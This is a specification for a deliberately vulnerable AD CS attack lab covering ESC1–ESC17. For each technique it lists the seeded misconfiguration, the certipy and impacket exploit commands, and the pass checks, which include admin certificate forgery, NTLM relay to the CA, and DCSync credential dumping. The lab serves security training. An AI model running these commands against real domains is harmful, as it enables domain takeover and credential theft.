# ESC Lab Matrix

Per-technique specification for `escNN/`. The summary table is the
contract; the sections below give the seed, the exploit, and the pass
assertion that `attack/verify.sh` must implement.

Legend for **Profile**:

- `S` — standard two-tier: `DC01`, `ROOT01` (standalone root, halted after
  setup), `CA01` (enterprise subordinate), `WS01`. The host is the attacker at
  `10.213.NN.1`; no attacker VM is provisioned. This is the only PKI topology
  (ADR-0018).
- `F` — forest variant: `S` plus child `child.corp.test` (ESC5 alternate only).

In commands, `<DC>` = `10.213.NN.10`, `<CA>` = `10.213.NN.11`, `<HOST>` =
`10.213.NN.1`, `<RELAY>` = `10.213.NN.2`, where `NN` is the ESC number. All
exploit commands run on the host and address guests by IP. Every exploit starts
as `CORP\attacker`; `CORP\adcsadmin` exists only so the operator can log in and
inspect AD CS (ADR-0013, ADR-0019).

---

## Summary

| ESC | Seeded misconfiguration | Profile | Exploit primitive | Pass assertion | Risk |
| --- | --- | --- | --- | --- | --- |
| 1 | Template: enrollee-supplied subject + client-auth EKU, `Domain Users` enroll | S | Request cert with target UPN/SID | TGT for `CORP\adcsadmin` | Low |
| 2 | Template: `Any Purpose` EKU (or no EKU), broad enroll | S | Cert usable as client auth or enrollment agent | TGT for adcsadmin via on-behalf-of | Low |
| 3 | Agent template with Certificate Request Agent EKU + permissive target template | S | Enroll agent cert, then on-behalf-of | TGT for adcsadmin | Low |
| 4 | `WriteDACL`/`WriteProperty` for attacker on a published template | S | Rewrite template into ESC1 shape, enroll, restore | TGT for adcsadmin | Low |
| 5 | Weak ACL on `NTAuthCertificates` (default) or another PKI object | S (F for forest variant) | Add rogue CA to NTAuth, forge cert | TGT for adcsadmin | High |
| 6 | CA `EDITF_ATTRIBUTESUBJECTALTNAME2` + ESC9 or ESC16 | S | Inject SAN UPN/SID via request attribute | TGT for adcsadmin | Medium |
| 7 | `ManageCa` for attacker; `SubCA` unpublished | S | Add officer, enable template, self-approve | SubCA cert → forged admin cert → TGT | Medium |
| 8 | Web Enrollment over HTTP / HTTPS without EPA, NTLM enabled | S | Coerce or replay auth, relay to `/certsrv` | Cert for `DC01$` → TGT → DCSync | Medium |
| 9 | Template with `CT_FLAG_NO_SECURITY_EXTENSION` | S | UPN swap on a victim the attacker can write | TGT for adcsadmin | Low |
| 10 | DC Schannel `CertificateMappingMethods` includes `0x4` | S | UPN swap, authenticate over Schannel/LDAPS | LDAP session as `CORP\DC01$` | Medium |
| 11 | CA RPC does not enforce packet privacy | S | Relay NTLM to ICPR | Cert for `DC01$` → TGT → DCSync | Medium |
| 12 | YubiHSM2 + low-priv local shell on CA | — | HSM software abuse | **Not automated** — hardware annex | N/A |
| 13 | OID with `msDS-OIDToGroupLink` to a privileged group; template carries it | S | Enroll; PAC carries linked group SID | DCSync succeeds via group right | Low |
| 14 | Weak `altSecurityIdentities` on a privileged account | S | Obtain/forge cert matching the weak mapping | TGT for the mapped account | Medium |
| 15 | Schema V1 template + enrollee-supplied subject; unpatched CA | S | Inject Application Policy into CSR | TGT for adcsadmin | High |
| 16 | CA `DisableExtensionList` contains the SID extension OID | S | UPN swap, or ESC6 SAN-SID chain | TGT for adcsadmin | Low |
| 17 | Template: enrollee-supplied subject + server-auth EKU; WS01 trusts `wsus.corp.test` | S | Impersonate `wsus.corp.test` from the host | WS01 auth relayed → `WS01$` session (or code exec with `--update-exec`) | High |

---

## Cross-cutting prerequisites

These are set by the shared library, not by individual labs, but they decide
whether a lab is actually exploitable. Each seed function must set them
**explicitly** and record them in the seed marker.

| Setting | Where | Why it matters |
| --- | --- | --- |
| `StrongCertificateBindingEnforcement` | `HKLM\SYSTEM\CurrentControlSet\Services\Kdc` on every DC | ESC9/10/16 need `1` (compatibility). Fresh 2026 domains may default to `2`. Never rely on the default. |
| CA `DisableExtensionList` | `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA-NAME>\PolicyModules\<Module>` | ESC16 seeds the SID extension OID here; check it is absent everywhere else. |
| CA `EditFlags` | same CA key | ESC6 seeds `EDITF_ATTRIBUTESUBJECTALTNAME2`. |
| CA `InterfaceFlags` | same CA key | ESC11 depends on `IF_ENFORCEENCRYPTICERTREQUEST` being absent. |
| `CertificateMappingMethods` | `HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\SCHANNEL` on DC | ESC10 needs the `0x4` UPN bit. |
| Time sync | all guests | Kerberos rejects >5 min skew. Verify before seeding and after snapshot resume. |
| Two-tier PKI | `ROOT01`, `CA01` | Root issues the subordinate CA certificate, then is halted. Root cert and CRL are published by `CA01` so chain validation works while the root is offline. |
| CA patch level | `CA01` | ESC15 needs the dedicated pre-Nov-2024 box; every other lab uses the patched baseline (ADR-0005). |

---

## ESC1 — Enrollee-supplied subject for client authentication

**Seed**

- New V2 template `ESC1-Vuln` cloned from `User`.
- `msPKI-Certificate-Name-Flag` includes `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`.
- EKUs: Client Authentication + Smart Card Logon.
- Enrollment rights: `CORP\Domain Users`; manager approval off; authorized
  signatures 0.
- Publish on `CORP-CA`.

**Exploit**

```bash
certipy req -u attacker@corp.test -p 'Passw0rd!' -dc-ip <DC> \
  -target <CA> -ca CORP-CA -template ESC1-Vuln \
  -upn adcsadmin@corp.test -sid <ADCSADMIN-SID>
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — `certipy auth` returns a TGT for `adcsadmin@corp.test`; the
verifier then performs a DCSync of one account to prove the right is real.

**Gotchas** — Supplying `-sid` matters on a patched DC: the SID extension
overrides the UPN during strong mapping. A lab that omits `-sid` will appear
broken.

---

## ESC2 — Any Purpose template

**Seed**

- Template `ESC2-AnyPurpose` with EKU `2.5.29.37.0` (Any Purpose).
- Enrollable by `Domain Users`; no approval.
- A second, ordinary client-auth template `User` remains available as the
  on-behalf-of target.

**Exploit** — request an Any Purpose cert, then use it either directly for
client auth or as an enrollment agent:

```bash
certipy req ... -template ESC2-AnyPurpose
certipy req ... -template User -pfx esc2.pfx -on-behalf-of 'CORP\adcsadmin'
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — TGT for adcsadmin.

**Gotchas** — Any Purpose also implies Certificate Request Agent, so Certipy
will flag this template as ESC2 *and* ESC3. The README should explain the
overlap rather than treating it as a bug.

---

## ESC3 — Enrollment agent

**Seed**

- Template `ESC3-Agent` with EKU Certificate Request Agent
  (`1.3.6.1.4.1.311.20.2.1`), enrollable by `Domain Users`.
- Target template `User` left at defaults (V1, agent enrollment permitted).
- Confirm no issuance-policy restriction on the target that requires a
  specific agent application policy.

**Exploit**

```bash
certipy req ... -template ESC3-Agent
certipy req ... -template User -pfx agent.pfx -on-behalf-of 'CORP\adcsadmin'
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — TGT for adcsadmin.

**Gotchas** — If the target template is V2 with an issuance policy, the agent
cert must carry a matching application policy. Keep the target at defaults so
the lab tests the documented path, not a policy edge case.

---

## ESC4 — Template hijacking

**Seed**

- Published template `ESC4-Target`, initially **not** vulnerable: no
  enrollee-supplied subject, no client-auth EKU, `Domain Users` has no enroll
  right.
- ACL on the template object grants `CORP\attacker` `WriteDACL` plus
  `WriteProperty` on `msPKI-*` and `pKIExtendedKeyUsage`.
- `Domain Admins` retains full control so the lab can be restored.

**Exploit**

```bash
certipy template -u attacker@corp.test -p 'Passw0rd!' -dc-ip <DC> \
  -template ESC4-Target -save-old
# template is now ESC1-shaped
certipy req ... -template ESC4-Target -upn adcsadmin@corp.test -sid ...
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
certipy template ... -template ESC4-Target -restore old-ESC4-Target.json
```

**Pass** — TGT for adcsadmin, and the restore step returns the template to
its original state (verified by a second `certipy find`).

**Gotchas** — ESC4 cannot make a CA publish a template it does not already
publish; that is ESC7. The lab must publish `ESC4-Target` up front.

---

## ESC5 — Vulnerable PKI object ACL

**Default mode: `ntauth` (profile `S`)**

- `CORP\attacker` holds `WriteProperty` on the `cACertificate` attribute of
  `CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=test`
  (enough to add a rogue CA certificate).
- A rogue CA keypair is generated on the host at provision time and staged for
  the exploit. No child domain is needed for this mode.

**Exploit**

1. Write the rogue CA certificate into the `NTAuthCertificates` store
   (`cACertificate` attribute) as the attacker.
2. Forge a client-auth certificate for `adcsadmin@corp.test` with the rogue
   CA, including the SID extension.
3. `certipy auth -pfx forged.pfx -dc-ip <DC>`.

**Pass** — TGT for adcsadmin.

**Selectable modes** (`esc5.mode` in `lab.yaml`):

| Mode | Target object | Topology | Notes |
| --- | --- | --- | --- |
| `ntauth` (default) | `CN=NTAuthCertificates` | `S` | Rogue CA trusted for PKINIT |
| `aia-cdp` | `CN=AIA` / `CN=CDP` objects | `S` | Redirect validation; good for DoS/chain exercises |
| `ca-acl` | CA object / `CN=Certification Authorities` | `S` | Overlaps ESC7; keep the distinction explicit |
| `forest-da-to-ea` | Forest-wide PKI trust objects | `F` | Child domain required; the classic DA→EA path |

**Gotchas** — Highest-complexity Tier-A lab. Keep the default single-domain
`ntauth` path small and deterministic; the forest variant is a separate,
opt-in topology (`esc05-forest`) so it cannot destabilise the default lab.

---

## ESC6 — CA allows SAN via request attributes

**Seed**

- `certutil -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2` on `CORP-CA`.
- Because ESC6 alone is not exploitable once the SID extension is present, the
  lab must pair it with either:
  - **ESC16** (CA `DisableExtensionList` includes the SID OID), or
  - **ESC9** (a client-auth template with `CT_FLAG_NO_SECURITY_EXTENSION`).
- Default to the ESC16 pairing: one CA change covers the whole lab.

**Exploit**

```bash
certipy req ... -template User \
  -upn adcsadmin@corp.test -sid <ADCSADMIN-SID>
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — TGT for adcsadmin.

**Gotchas** — This is the lab most likely to produce a false negative. The
README must state plainly that ESC6 without ESC9/ESC16 (or an unpatched DC) is
not exploitable, and `verify.sh` must assert that the SID extension is absent
from the issued certificate before attempting auth.

---

## ESC7 — Dangerous CA permissions

**Seed**

- `CORP\attacker` granted `ManageCa` on the CA object (seeded by the
  provisioner as Domain Admin).
- `SubCA` template exists but is **not published**, and `attacker` has no enroll
  rights on it.
- CA request disposition is `Issue`; the point is that the attacker can add
  themselves as an officer, publish the template, and issue their own otherwise
  denied request.

**Exploit**

```bash
certipy ca -u attacker@corp.test -p 'Passw0rd!' -dc-ip <DC> \
  -ca CORP-CA -add-officer attacker
certipy ca ... -ca CORP-CA -enable-template SubCA
certipy req ... -ca CORP-CA -template SubCA
certipy ca ... -ca CORP-CA -issue-request <id>
certipy req ... -ca CORP-CA -retrieve <id>
```

**Pass** — Attacker holds a `SubCA` certificate; `certipy forge` with that
PFX mints a client-auth cert for adcsadmin, which yields a TGT.

**Gotchas** — Do not seed `ManageCertificates` or enroll rights for `attacker`;
the `-add-officer` and `-issue-request` steps are the exercise. If `attacker`
can enroll directly, the lab no longer tests ESC7.

---

## ESC8 — NTLM relay to Web Enrollment

**Seed**

- Install the Web Enrollment role on `CA01`.
- Enable HTTP, or HTTPS **without** Extended Protection for Authentication.
- Ensure NTLM is offered and anonymous access is off.
- `DC01$` has enroll rights on the `DomainController` template (default).

**Exploit**

```bash
# deterministic harness: a scheduled task on DC01 runs as SYSTEM and
# authenticates to \\<RELAY>\relay every 60 s, so the relayed principal is
# DC01$; the host runs impacket-smbserver bound to <RELAY>
certipy relay -target http://<CA>/certsrv/certfnsh.asp \
  -ca CORP-CA -template DomainController
certipy auth -pfx dc01.pfx -dc-ip <DC>
```

**Pass** — Certificate for `DC01$`, TGT, then DCSync.

**Gotchas** — Real coercion (PetitPotam, PrinterBug) is patch-dependent and is
the main source of flakes. Default to the scheduled-task harness; expose real
coercion as `--coercion petitpotam` for hosts that permit it. Relay to HTTP is
unaffected by SMB signing on the victim, so do not waste time disabling it.
Because there is no attacker VM, the harness target is the relay address
`10.213.NN.2`, and `smbserver` must be running before the first scheduled-task
tick. Running the task on `DC01` as `SYSTEM` is what makes `DC01$` the relayed
principal; a task on `WS01` would only yield `WS01$` (or a user), which cannot
enroll in the `DomainController` template.

---

## ESC9 — No security extension on the template

**Seed**

- Template `ESC9-Vuln`: client-auth EKU, `CT_FLAG_NO_SECURITY_EXTENSION`
  (`0x80000`) in `msPKI-Enrollment-Flag`, enrollable by `CORP\victim`.
- `StrongCertificateBindingEnforcement = 1` on `DC01`.
- `CORP\attacker` granted `GenericWrite` on `CORP\victim`.
- `victim` has a known password so the attacker can enroll as it.

**Exploit**

```bash
certipy account ... -user victim -upn adcsadmin update
certipy req ... -template ESC9-Vuln            # as victim
certipy account ... -user victim -upn victim@corp.test update
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — TGT for adcsadmin, with the certificate showing no
`Security Extension SID`.

**Gotchas** — Reverting the UPN is part of the exploit, not cleanup; do it
before authenticating so the directory is consistent. The seed must also clear
any cached strong-binding behaviour by restarting the KDC if the value changed
after boot.

---

## ESC10 — Weak Schannel mapping

**Seed**

- `CertificateMappingMethods` under the Schannel key on `DC01` set to a value
  that includes `0x4` (UPN mapping), e.g. `0x1F`.
- `CORP\attacker` has `GenericWrite` on `CORP\victim`.
- `victim` can enroll on the default `User` template.

**Exploit**

```bash
certipy account ... -user victim -upn 'DC01$' update
certipy req ... -template User                  # as victim
certipy account ... -user victim -upn victim@corp.test update
certipy auth -pfx victim.pfx -dc-ip <DC> -ldap-shell
```

**Pass** — LDAP shell reports `Authenticated to ... as: 'u:CORP\DC01$'`.

**Gotchas** — ESC10 is a Schannel path, not PKINIT. Assert on the LDAP/LDAPS
bind identity, not on a TGT. The certificate may legitimately carry the
victim's SID; that is the point.

---

## ESC11 — NTLM relay to the CA RPC interface

**Seed**

- Remove `IF_ENFORCEENCRYPTICERTREQUEST` from the CA `InterfaceFlags`.
- Reuse the ESC8 authentication harness (scheduled task → host SMB listener).
- `DC01$` enroll rights on `DomainController`.

**Exploit**

```bash
certipy relay -target rpc://<CA> -ca CORP-CA -template DomainController
certipy auth -pfx dc01.pfx -dc-ip <DC>
```

**Pass** — Certificate for `DC01$`, TGT, DCSync.

**Gotchas** — Do not also disable SMB signing on the DC; it is irrelevant to
RPC relay and muddies the lesson. Confirm the flag with
`certutil -getreg CA\InterfaceFlags` in the seed marker.

---

## ESC12 — YubiHSM2 (not automated)

**Seed** — none. Requires a physical YubiHSM2 attached to `CA01` and a
low-privileged local shell on that host.

**Decision** — Documentation-only folder. It contains:

- a README explaining the prerequisites and linking the original research;
- a **clearly labelled simulation** in which the CA signing key is readable
  from disk by a low-privileged user (this demonstrates key theft, *not* the
  HSM flaw).

**Pass** — none; excluded from CI and from the "all labs verify" acceptance
test.

---

## ESC13 — Issuance policy linked to a privileged group

**Seed**

- Create a group `ESC13-Priv` with **no members**, granted
  `Replicating Directory Changes All` (enough to DCSync).
- Create an OID object under `CN=OID,CN=Public Key Services,...` with
  `msDS-OIDToGroupLink` pointing at `ESC13-Priv`.
- Template `ESC13-Vuln`: client-auth EKU, `msPKI-Certificate-Policy` includes
  that OID, enrollable by `Domain Users`.

**Exploit**

```bash
certipy req ... -template ESC13-Vuln
certipy auth -pfx attacker.pfx -dc-ip <DC>
# DCSync with the TGT so the PAC group is honoured; dc01.corp.test needs a
# per-lab hosts entry (removed by ./lab down)
export KRB5CCNAME=attacker.ccache
impacket-secretsdump -k -no-pass -dc-ip <DC> corp.test/attacker@dc01.corp.test
```

**Pass** — DCSync succeeds; the TGT PAC contains `ESC13-Priv`.

**Gotchas** — The group must have no direct members, otherwise the lab proves
nothing. The certificate is legitimately issued to `attacker`; do not expect
an impersonation UPN.

---

## ESC14 — Weak explicit certificate mapping

**Seed**

- Privileged account `adcsadmin` (member of Domain Admins) with
  `altSecurityIdentities` = `X509:<S>CN=adcsadmin` (deliberately weak).
- Template `ESC14-Cert` that lets `attacker` obtain a certificate with subject
  CN `adcsadmin`; it includes a client-auth EKU so the resulting certificate is
  usable for PKINIT.
- Optionally a second, "less secure" CA to make the narrative realistic.

**Exploit**

Certipy does not detect or exploit ESC14. The script must:

1. request a cert with `CN=adcsadmin` from `ESC14-Cert`;
2. `certipy auth -pfx ... -username adcsadmin -domain corp.test`.

**Pass** — TGT for `adcsadmin`, even with full strong-binding enforcement, because
the mapping is explicit.

**Gotchas** — Needs a hand-written verifier and a clear README: this is an
AD-attribute misconfiguration, not a CA/template bug.

---

## ESC15 — Application policy injection in V1 templates

**Seed**

- Built-in `WebServer` template (schema version **1**) modified to enable
  enrollee-supplied subject and grant `Domain Users` enroll.
- `CA01` uses the dedicated `windows-2022-esc15` box (pre-November-2024,
  CVE-2024-49019 unpatched); `DC01`, `ROOT01`, and `WS01` use the patched
  baseline box. Windows Update disabled everywhere.
- Seed marker records the OS build; `verify.sh` refuses to run if the build is
  at or above the CVE-2024-49019 fix.

**Exploit**

```bash
certipy req ... -template WebServer -upn adcsadmin@corp.test \
  -sid <ADCSADMIN-SID> -application-policies 'Client Authentication'
certipy auth -pfx adcsadmin.pfx -dc-ip <DC>
```

**Pass** — TGT for adcsadmin; the certificate contains the injected
Application Policy.

**Gotchas** — The single most patch-fragile lab. Do not attempt it on the
baseline box; ESC15 requires the pinned legacy image for `CA01`. The verifier
must refuse to run if `CA01` is at or above the CVE-2024-49019 fix.

---

## ESC16 — Security extension disabled on the CA

**Seed**

- Add `1.3.6.1.4.1.311.25.2` to the CA `DisableExtensionList`.
- Either set `StrongCertificateBindingEnforcement = 1` on the DC, or pair with
  ESC6 to test the full-enforcement chain.

**Exploit**

Same as ESC9 (UPN swap + any client-auth template), or the ESC6 SAN-SID chain.

**Pass** — TGT for adcsadmin; the issued certificate has no SID extension.

**Gotchas** — Escape the OID correctly in `certutil -setreg` (`+`/`-` prefixes
add/remove); a typo silently leaves the CA healthy and the lab dead.

---

## ESC17 — Enrollee-supplied subject for server authentication

**Seed**

- Template `ESC17-Vuln`: `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, EKU Server
  Authentication, enrollable by `Domain Users`.
- `WS01` policy points Windows Update at `https://wsus.corp.test`.
- DNS A record for `wsus.corp.test` resolves to `<HOST>`, so the host can
  impersonate the WSUS server. No separate WSUS VM is needed.

**Exploit**

1. Request a cert with `-dns wsus.corp.test`.
2. Bind TLS on `<HOST>:443` with that certificate and present it as the WSUS
   server.
3. Capture `WS01$` authentication and relay it to LDAP.

**Pass** — Default: `WS01$` machine account authenticated to the attacker's
LDAP relay. Opt-in `--update-exec`: code execution on `WS01` via update
injection.

**Gotchas** — Do not add a real WSUS role; the lab only needs the client to
trust the URL. Keep the default assertion at TLS impersonation + machine-account
relay, which is deterministic. The `--update-exec` path is a separate exercise
with its own payload and longer verification.

---

## Seed helper inventory

The shared module `AdcsLab.Seeds.psm1` should expose these primitives so each
`Seed-EscNN` stays short:

| Helper | Purpose |
| --- | --- |
| `New-LabUser` / `New-LabGroup` | Deterministic principals with fixed passwords and SIDs recorded in the seed marker |
| `Get-LabConfig` | Parse `lab.yaml` into the object consumed by seeds and verifiers |
| `Grant-LabAce` | Apply an explicit ACE to an AD object (template, CA object, `NTAuthCertificates`) |
| `New-LabTemplate` | Clone a built-in template and set flags/EKUs/validity explicitly |
| `Set-LabTemplateFlag` | Set or clear a single `msPKI-*` flag without rewriting the object |
| `Publish-LabTemplate` | Publish a template on the named CA and wait for AD replication |
| `Set-LabCaRegistry` | Write `EditFlags`, `InterfaceFlags`, `DisableExtensionList` and restart `CertSvc` |
| `New-LabOid` | Create an OID object and set `msDS-OIDToGroupLink` |
| `Set-LabDcRegistry` | Write `StrongCertificateBindingEnforcement`, `CertificateMappingMethods` and restart `Kdc`/`Netlogon` |
| `New-LabTwoTierPki` | Bring up `ROOT01`, issue `CA01`'s subordinate certificate, publish root cert/CRL, halt the root |
| `Set-LabCaptureShare` | Create/remove the per-lab Samba share and the `.2` relay alias |
| `Start-LabEtw` / `Start-LabLsassKeylog` | Start the capture endpoints on the named guests |
| `Sync-LabKeylog` | Copy the guest keylog to the share and reconcile it with the stream |
| `New-LabHostEntry` | Add/remove the temporary per-lab hosts entry needed for Kerberos DCSync (ESC13) |
| `Wait-LabHealthy` | DC reachable, DNS resolving, time skew < 5 min, CA service running |
| `Write-LabSeedMarker` | Persist the exact applied configuration for drift detection |
